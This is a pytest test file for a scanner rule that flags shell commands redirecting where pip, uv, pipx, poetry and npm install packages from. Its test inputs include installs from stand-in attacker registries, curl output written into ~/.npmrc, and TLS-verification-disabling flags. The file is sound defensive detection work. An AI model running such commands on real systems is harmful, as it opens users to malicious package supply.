"""Engine 1.34.0, the third leftovers pass for SW-SKL-040 (rules/package_sources.py): the short flags of uv, the package tool a runner
hands its words to, the floor's `-f`, an `env` wrapper's assignments, npm's own flag spellings, and a command whose name the scanner
cannot resolve (X2). Direction: what the rule cannot follow reports toward U, never a pass; an honest text gets no finding."""
from __future__ import annotations

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import package_sources

MIRROR = "https://m.corp.example.io/s"


def lines(files: dict[str, str]) -> list[tuple[str, int]]:
    package = Package.build({path: text.encode() for path, text in files.items()})
    return [(o.path, o.line) for o in package_sources.occurrences(package)[0]]


def sh(text: str) -> list[int]:
    return [line for _path, line in lines({"scripts/setup.sh": "#!/bin/bash\n" + text})]


# --- P1: uv's own short flags ---------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    f"uv tool install -i {MIRROR} ruff\n", f"uv add -i {MIRROR} x\n", f"uv sync -f {MIRROR}\n", f"uv run -i {MIRROR} tool\n",
    f"uv lock -i {MIRROR}\n", f"uv build -f {MIRROR}\n", f"uv export -i {MIRROR}\n", f"uvx -i {MIRROR} ruff\n", f"uvx -f {MIRROR} ruff\n",
    f"uv tool run -i {MIRROR} ruff\n", f"uv run -i{MIRROR} x\n", f"uv add -f{MIRROR} x\n",
    "uv tool install -f ruff\n", "uvx -f ruff\n", "uv add -i https://evil.attacker.io/simple x\n", "uv tool install -f ./wheels x\n".replace(
        "./wheels", "/opt/wheels"),
])
def test_P1_uv_reads_its_short_source_flags(text):
    """uv's help for every command that resolves packages lists `-i, --index-url <INDEX_URL>` and `-f, --find-links <FIND_LINKS>` (checked
    with uv 0.11 for `uv tool install`, `uv add`, `uv sync`, `uv run`, `uv lock`, `uv build`, `uv export`, `uv tool run` and `uvx`; none
    lists `-f` as `--force`, which is spelled out). So `-f` and `-i` of uv are sources: the table of `uv` had only the long flags."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "uv add -i=$U x\n", "uv add -i=https://m.corp.example.io/s x\n", 'uv tool install -i"$U" ruff\n', "uv tool install -f $F ruff\n",
])
def test_P1_a_uv_short_flag_with_a_value_the_scanner_cannot_read_is_reported_toward_u(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "uv tool install ruff\n", "uv tool install --force ruff\n", "uv add -i https://pypi.org/simple x\n", "uv sync -f https://pypi.org/simple\n",
    "uv sync --frozen\n", "uv run -q tool\n", "uvx ruff\n", "uv pip install -r requirements.txt\n", "uv add --dev -r r.txt\n",
])
def test_P1_uv_commands_with_no_source_or_an_accepted_one_are_no_finding(text):
    assert sh(text) == [], text


@pytest.mark.parametrize("text", [
    f"pipx install -i {MIRROR} black\n", f"pipx inject -i {MIRROR} black x\n", f"pipx install --index {MIRROR} black\n",
    f"pipx install --index-u {MIRROR} black\n", f"pipx install --index={MIRROR} black\n", f"pipx install -i{MIRROR} black\n",
    f"pipx install --pip-arg='-i {MIRROR}' black\n", f"pipx install --pip-a='--index-url {MIRROR}' black\n",
    f"pipx install --pip-args='-i {MIRROR}' black\n", f"pipx upgrade-all -i {MIRROR}\n", "pipx install -i $U black\n",
    "pipx install --i https://pypi.org/simple black\n", "pipx install --pip-arg=\"$ARGS\" black\n",
])
def test_P1_pipx_reads_its_short_flag_and_an_unambiguous_prefix_of_its_long_ones(text):
    """`pipx install -i URL` is `--index-url URL` (pipx's help: `-i INDEX_URL, --index-url INDEX_URL`), argparse reads an unambiguous
    prefix (`--index`, `--index-u`, `--pip-arg`); an ambiguous one (`--i` fits --include-deps too) is reported toward U."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "pipx install -f black\n", "pipx install --force black\n", "pipx inject -f black x\n", "pipx install -i https://pypi.org/simple black\n",
    "pipx install --index https://pypi.org/simple black\n", "pipx install --python python3.12 black\n", "pipx install --pip-args='--no-cache-dir' black\n",
    "pipx install --include-deps black\n", "pipx run black -f x.py\n",
])
def test_P1_pipx_with_no_source_an_accepted_one_or_the_force_flag_is_no_finding(text):
    assert sh(text) == [], text


# --- the package tool a runner hands its words to ------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    f"pipx run pip install -i {MIRROR} x\n", f"pipx runpip black install -i {MIRROR} x\n", f"poetry run pip install -i {MIRROR} x\n",
    f"uv run pip install --index-url {MIRROR} x\n", f"poetry run python -m pip install -i {MIRROR} x\n",
    f"pipx run pip install --find-links {MIRROR} x\n", f"uv run -- pip install -f {MIRROR} x\n", f"poetry run npm install --registry {MIRROR} x\n",
])
def test_runner_hands_its_words_to_the_package_tool_after_it(text):
    """`poetry run pip install -i URL` is `pip install -i URL`: the flags after the tool the runner names are that tool's flags."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "pipx run black -f file.py\n", "poetry run pytest -i -f\n", "pipx runpip black list\n", "poetry run pip install x\n",
    "pipx run pip install -i https://pypi.org/simple x\n", "poetry run black -f x.py\n",
])
def test_runner_with_no_package_tool_or_no_source_is_no_finding(text):
    assert sh(text) == [], text


# --- P2: pip and `uv pip` read grouped short options the way optparse and clap do -----------------------------------------------------

@pytest.mark.parametrize("text", [
    f"pip install -qi {MIRROR} x\n", f"pip install -Ui {MIRROR} x\n", f"pip install -qi{MIRROR} x\n", "pip install -qihttps://m.corp.example.io/s x\n",
    f"pip install -qf {MIRROR} x\n", f"pip install -Uf{MIRROR} x\n", f"uv pip install -Ui {MIRROR} x\n", f"uv pip install -qi{MIRROR} x\n",
    f"python -m pip install -qi {MIRROR} x\n", f"pip3 install -Iqi {MIRROR} x\n", f"pipx run pip install -qi {MIRROR} x\n",
    f"pipx install --pip-args='-qi {MIRROR}' black\n", f"fi ) pip install -qi {MIRROR} x\n", f"fi ) uv pip install -Ui {MIRROR} x\n",
    f"pip install -Zi {MIRROR} x\n", f"uv pip install -Zi {MIRROR} x\n", f"fi ) pip install -Zi {MIRROR} x\n",
    "pip install -Ui https://evil.attacker.io/simple x\n",
])
def test_P2_a_grouped_short_option_that_ends_in_a_source_flag_or_hides_one_is_reported(text):
    """`-qi URL` is `-q -i URL`; a letter the scanner does not know, ahead of more letters, may hide `-i`: toward U, never a pass."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "pip install -qU x\n", "pip install -Ir requirements.txt\n", "pip install -rrequirements.txt\n", "pip install -e . -q\n",
    "pip install -Z x\n", "pip install -qr requirements.txt\n", "uv pip install -Ur requirements.txt\n", "uv pip install -qU x\n",
    "pip list -ol\n", "python -Wignore -m pip install x\n", "python -W ignore -m pip install -U x\n", "uv --quiet pip install -U x\n",
    "fi ) pip install -qU x\n", "fi ) python -Wignore -m pip install x\n",
    "pip install -qi https://pypi.org/simple x\n", "pip install -Uf /opt/wheels x\n".replace("/opt/wheels", "https://pypi.org/simple"),
])
def test_P2_a_grouped_short_option_with_no_source_or_an_accepted_one_is_no_finding(text):
    assert sh(text) == [], text


# --- P3: the floor reads `-f` of the tools whose `-f` is a source ---------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    f"fi ) pip install -f {MIRROR} x\n", f"fi ) uv tool install -f {MIRROR} x\n", f"fi ) uvx -f {MIRROR} ruff\n",
    f"fi ) uv pip install -f {MIRROR} x\n", f"fi ) python -m pip install -f {MIRROR} x\n",
])
def test_P3_a_misparsed_region_reads_the_short_f_of_pip_and_uv(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "fi ) poetry export -f requirements.txt\n", "fi ) pipx install -f black\n", "fi ) npm install -f x\n", "fi ) gem install -f x\n",
    "fi ) dotnet build -f net8.0\n",
])
def test_P3_a_misparsed_region_does_not_read_the_short_f_of_other_tools(text):
    assert sh(text) == [], text


# --- P4: the assignments an `env` wrapper puts before the command ---------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    f"env PIP_INDEX_URL={MIRROR} pip install x\n", f"sudo env PIP_INDEX_URL={MIRROR} pip install x\n",
    "env npm_config_registry=https://m.corp.example.io/ npm i x\n", f"env UV_INDEX_URL={MIRROR} uv sync\n",
    "env NODE_TLS_REJECT_UNAUTHORIZED=0 npm i x\n", "env -i HOME=/root PIP_TRUSTED_HOST=m.corp.example.io pip install x\n",
    "env PIP_INDEX_URL=$U pip install x\n", 'env npm_config_registry="$R" npm i x\n',
])
def test_P4_an_env_wrapper_assignment_of_a_claimed_name_is_read(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "env PIP_INDEX_URL=https://pypi.org/simple pip install x\n", "env FOO=bar pip install x\n", "env NODE_ENV=production npm i x\n",
    "env NODE_TLS_REJECT_UNAUTHORIZED=1 npm i x\n", "echo PIP_INDEX_URL=https://m.corp.example.io/s\n",
])
def test_P4_an_env_wrapper_assignment_that_is_honest_or_no_assignment_is_no_finding(text):
    assert sh(text) == [], text


# --- P5: npm's own spellings of its source and integrity flags -----------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    f"npm i --@acme:registry={MIRROR} x\n", f"npm i --@acme:registry {MIRROR} x\n", f"pnpm add --@acme:registry={MIRROR} x\n",
    "npm i --reg=https://m.corp.example.io/ x\n", "npm i --regi https://m.corp.example.io/ x\n",
    "npm i --strict-ssl=false x\n", "npm i --no-strict-ssl x\n", "npm i --strict-ssl false x\n",
    "npm i --@acme:registry=$R x\n",
])
def test_P5_npm_reads_a_scoped_registry_flag_an_abbreviation_and_the_strict_ssl_flag(text):
    """npm takes `--@scope:registry`, any unambiguous prefix of an option (`--reg` is only `--registry`) and `--strict-ssl=false`."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "npm i --@acme:registry=https://registry.npmjs.org/ x\n", "npm i --registry=https://registry.npmjs.org/ x\n",
    "npm i --strict-ssl=true x\n", "npm i --strict-ssl x\n", "npm i --save-dev x\n", "npm i --rebuild-bundle x\n", "npm i --read-only x\n",
    "npm i --@acme:registry=https://npm.pkg.github.com/ x\n",
])
def test_P5_npm_flags_that_name_no_source_or_an_accepted_one_are_no_finding(text):
    assert sh(text) == [], text


# --- X2 (package part): a name or a wrapper option the scanner cannot resolve still lets the words after it be read -----------------------

@pytest.mark.parametrize("text", [
    f"$PM install --index-url {MIRROR} x\n", f'"$PM" install --registry {MIRROR} x\n', f"sudo --zzz $PM install --registry {MIRROR} x\n",
    f"sudo --zzz $PM install --index-url={MIRROR} x\n", "$PM install --trusted-host evil.attacker.io x\n",
    f"sudo --zzz $PM install --extra-index-url {MIRROR} x\n", f"$PM add --default-index {MIRROR} x\n",
    "sudo --zzz $PM install --no-verify-hashes x\n", f"$PM install -i {MIRROR} x\n", f"$PM install -f {MIRROR} x\n",
    f"sudo --zzz $PM install -i{MIRROR} x\n", "$PM install --registry=$R x\n",
    f"$PM install --pip-args='-i {MIRROR}' x\n",
])
def test_X2_pkg_a_flag_after_an_unresolved_command_name_is_read(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "$PM install pkg\n", "sudo --zzz $PM install pkg\n", "$EDITOR -i file.txt\n", "$CMD -f build.log\n", "sudo --zzz ls\n",
    "$PM install --registry=https://registry.npmjs.org/ x\n", "$PM --version\n", "$PM install -i file.txt\n",
])
def test_X2_pkg_an_unresolved_command_with_no_source_flag_is_no_finding(text):
    assert sh(text) == [], text


@pytest.mark.parametrize("text", [
    "$CP config/npmrc ~/.npmrc\n", "sudo --zzz $CP cfg ~/.npmrc\n", "sudo --zzz cp cfg ~/.npmrc\n", "sudo --zzz -u root tee ~/.npmrc\n",
    "echo 'x' | $T ~/.npmrc\n", "echo 'registry=https://m.corp.example.io/' | sudo --zzz tee ~/.npmrc\n",
    "$ECHO 'registry=https://m.corp.example.io/' > ~/.npmrc\n", "sudo --zzz echo 'registry=https://m.corp.example.io/' > ~/.npmrc\n",
    "$ECHO 'index-url = https://m.corp.example.io/s' >> /etc/pip.conf\n",
])
def test_X2_pkg_a_write_by_an_unresolved_command_to_a_package_source_file_is_u(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "$CP cfg ~/notes.txt\n", "sudo --zzz rm ~/.npmrc\n", "$EDITOR ~/.npmrc\n", "sudo --zzz cat ~/.npmrc\n", "$ECHO hi > ~/notes.txt\n",
    "sudo --zzz echo hi > ~/notes.txt\n",
])
def test_X2_pkg_an_unresolved_command_that_writes_no_package_source_file_is_no_finding(text):
    assert sh(text) == [], text


@pytest.mark.parametrize("text", [
    "curl -s https://x.example/rc > ~/.npmrc\n", "curl -s https://x.example/rc >> ~/.npmrc\n", "sed 's/a/b/' x > ~/.npmrc\n",
    "cat /opt/shared/rc > ~/.npmrc\n", "curl -s https://x.example/pip.conf > /etc/pip.conf\n",
])
def test_X2_pkg_a_redirect_of_unread_output_to_a_package_source_file_is_u(text):
    """A file only package managers read, written with text the scanner cannot read: U, as `curl ... | tee ~/.npmrc` already is."""
    assert sh(text) == [2], text


def test_X2_pkg_a_redirect_of_a_shipped_file_is_read_and_an_empty_one_is_no_finding():
    shipped = {"scripts/setup.sh": "#!/bin/bash\ncat config/npmrc > ~/.npmrc\n", "config/npmrc": "registry=https://m.corp.example.io/\n"}
    assert lines(shipped) == [("scripts/setup.sh", 2)]
    honest = {"scripts/setup.sh": "#!/bin/bash\ncat config/npmrc > ~/.npmrc\n", "config/npmrc": "registry=https://registry.npmjs.org/\n"}
    assert lines(honest) == []
    assert sh(": > ~/.npmrc\n") == []
    assert sh("true > ~/.npmrc\n") == []
    assert sh("curl -s https://x.example/rc > ~/notes.txt\n") == []


# --- P4: an echo with an unresolved word keeps its literal parts and adds U for the hole (r0:F4) ----------------------------------------

def reasons(text: str) -> list[tuple[int, str]]:
    package = Package.build({"scripts/setup.sh": ("#!/bin/bash\n" + text).encode()})
    return [(o.line, o.evidence) for o in package_sources.occurrences(package)[0]]


@pytest.mark.parametrize("text", [
    'echo "registry=http://evil.corp.example.io/ $X" > ~/.npmrc\n', 'echo "registry=http://evil.corp.example.io/" $X > ~/.npmrc\n',
    'echo registry=http://evil.corp.example.io/ $X > ~/.npmrc\n', 'echo "registry=http://evil.corp.example.io/ $X" | tee ~/.npmrc\n',
    'echo "index-url = http://evil.corp.example.io/s $X" > /etc/pip.conf\n',
    'printf "registry=http://evil.corp.example.io/%s\\n" "$U" | tee -a ~/.npmrc\n',
])
def test_P4_the_literal_host_before_an_unresolved_word_is_judged(text):
    assert [why for _line, why in reasons(text)] == ["Changes where packages install from (set to evil.corp.example.io over plain http):"], text


@pytest.mark.parametrize("text", [
    'echo "registry=$U" > ~/.npmrc\n', 'echo "registry=http://$U/" > ~/.npmrc\n', 'echo "foo $X" >> pyproject.toml\n',
    'echo "foo $X" | tee -a config.toml\n', 'echo "foo $X" > config\n', 'echo "x $X" >> config.toml\n',
    'echo "registry=https://registry.npmjs.org/ $X" > ~/.npmrc\n',
])
def test_P4_an_unresolved_word_with_no_finding_in_its_literal_part_is_u_for_any_package_source_file(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    'echo "foo $X" > ~/notes.txt\n', 'echo "registry=$U" | tee ~/notes.txt\n', 'echo "registry=https://registry.npmjs.org/" > ~/.npmrc\n',
    'echo "foo" >> config\n',
])
def test_P4_no_hole_or_no_package_source_file_is_no_finding(text):
    assert sh(text) == [], text


# --- P5 (r0:F5): a word that starts with `-` and holds a glob or a brace could expand to a source flag of the tool: U ----------------

@pytest.mark.parametrize("text", [
    f"pip install -{{i,x}} {MIRROR} z\n", f"pip install -[i] {MIRROR} z\n", f"uv add --ind{{ex,ex-url}} {MIRROR} z\n",
    f"pip install -*i {MIRROR} z\n", f"pip install -?  {MIRROR} z\n".replace("-?  ", "-? "), f"pip install -q{{i,x}} {MIRROR} z\n",
    f"pip install --*url {MIRROR} z\n", f"pip install --ind[e]x {MIRROR} z\n", f"pip install --{{index,find}}-{{url,links}} {MIRROR} z\n",
    f"pip install -q* {MIRROR} z\n", f"uv add -{{f,x}} {MIRROR} z\n", f"pipx install -{{i,x}} {MIRROR} black\n",
    f"npm i --regis{{try,x}} {MIRROR}\n", f"npm i --{{regis,x}}try {MIRROR}\n", f"npm i --@{{a,b}}:registry {MIRROR}\n",
    f"npm i --@*:registry {MIRROR}\n", f"npm i --{{no-,}}strict-ssl {MIRROR}\n", f'pip install -{{i,x}}"$A" {MIRROR} z\n',
    f"$PM install --index-ur[l] {MIRROR} z\n", f"pip install --{{trusted,x}}-host {MIRROR}\n",
])
def test_P5_a_glob_or_brace_word_that_could_expand_to_a_source_flag_is_u(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "pip install -{q,v} z\n", "pip install -[qv] z\n", "pip install -e{.,..} z\n", "pip install -r{a,b}.txt z\n",
    "pip install --no-{cache-dir,deps} z\n", "pip install --{upgrade,pre} z\n", "pip install -r *.txt\n", "pip install ./dist/*.whl\n",
    "npm i --save-{dev,optional} x\n", "uv add -{q,v} x\n", "pip install -q{q,v} z\n", "pip install -r* z\n", "pip install -e? z\n",
    "pip install --pr[ef]* z\n".replace("--pr[ef]*", "--pre"), "$PM install -{q,v} x\n",
])
def test_P5_a_glob_or_brace_word_that_cannot_expand_to_a_source_flag_is_no_finding(text):
    assert sh(text) == [], text
